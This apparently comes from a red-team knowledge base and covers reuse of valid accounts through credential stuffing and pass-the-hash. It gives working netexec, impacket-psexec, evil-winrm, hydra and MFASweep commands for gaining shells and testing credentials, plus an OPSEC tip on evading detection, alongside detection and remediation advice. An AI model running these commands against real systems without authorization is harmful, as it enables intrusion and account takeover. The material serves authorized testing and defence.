---
id: IA-VALID-ACCOUNTS-REUSE
title: "Reuse of Valid Accounts (Credential Stuffing & Pass-the-Hash)"
category: initial-access
attack: ["T1078", "T1078.002", "T1110.004", "T1550.002"]
platforms: ["ad", "windows", "cloud", "network"]
tags: ["credential-stuffing", "pass-the-hash", "valid-accounts", "reuse"]
tools: ["netexec", "impacket", "evil-winrm", "hydra"]
risk: medium
---
# Reuse of Valid Accounts (Credential Stuffing & Pass-the-Hash)

> **ATT&CK:** T1078, T1078.002, T1110.004, T1550.002 · **Category:** Initial Access · **Platforms:** ad, windows, cloud, network · **OPSEC risk:** medium

## Overview

Reusing legitimate credentials — from a prior breach dump, a found or cracked password, or the same password reused across systems — grants access that looks like a normal user and bypasses exploit-based detections. On engagements this covers credential stuffing with known passwords, password reuse across VPN/apps/AD, and replaying a captured NT hash via pass-the-hash. It is often the pivot from a single leaked credential to broad access.

## Commands

```bash
# Validate a recovered credential across a host list and map every machine where it is reused (the blast radius).
netexec smb <TARGET> -u <USER> -p '<PASSWORD>' --continue-on-success
# Pass-the-hash over SMB using the NT hash instead of the cleartext password.
netexec smb <TARGET> -u <USER> -H <HASH>
# Get a SYSTEM shell via SMB using PtH; -hashes takes LMHASH:NTHASH, and an empty LM half is fine as :<HASH>.
impacket-psexec <DOMAIN>/<USER>@<TARGET> -hashes :<HASH>
# Interactive WinRM shell via PtH when 5985/5986 is open and the account is in Remote Management Users.
evil-winrm -i <TARGET> -u <USER> -H <HASH>
# Credential-stuff breach-dump login:pass pairs against a service to find reused passwords.
hydra -C breached_combos.txt <TARGET> ssh
# Check whether a reused M365 credential works across portals and where MFA is missing.
powershell -c "Import-Module .\MFASweep.ps1; Invoke-MFASweep -Username <USER>@<DOMAIN> -Password '<PASSWORD>'"
```

## Detection & OPSEC

Valid-account use is the hardest to catch because it authenticates successfully, so the telemetry is logon metadata rather than failures. On-prem you see Event ID 4624 (type 3 network, type 10 RDP); pass-the-hash specifically appears as an NTLM logon (4624 with Logon Process NtLmSsp / Authentication Package NTLM, and 4776 on the DC), often on an account that normally uses Kerberos — that mismatch plus a non-interactive SYSTEM logon from psexec (service install 7045, 4697) is the giveaway. Cloud reuse surfaces as Entra ID impossible-travel, unfamiliar-location, and anonymous-IP risk detections. Credential stuffing still produces 4625/50126 failure bursts before the hit. Use the credential during business hours from an expected-looking source to blend into normal logon patterns.

## Remediation

Require phishing-resistant MFA everywhere and block legacy auth so a valid password alone is insufficient. Eliminate password reuse: enforce unique passwords, screen against known-breached-password lists (Have I Been Pwned / Azure AD Password Protection), and rotate on compromise. Defeat pass-the-hash with LAPS (unique local-admin passwords), least-privilege local admin, the Protected Users group / Credential Guard, and disabling NTLM where feasible; segment the network and tier admin accounts so one credential cannot pivot everywhere. Monitor for NTLM logons on Kerberos-normal accounts, impossible-travel sign-ins, and admin logons from new sources.

## References

- https://attack.mitre.org/techniques/T1078/
- https://attack.mitre.org/techniques/T1550/002/
- https://www.netexec.wiki/

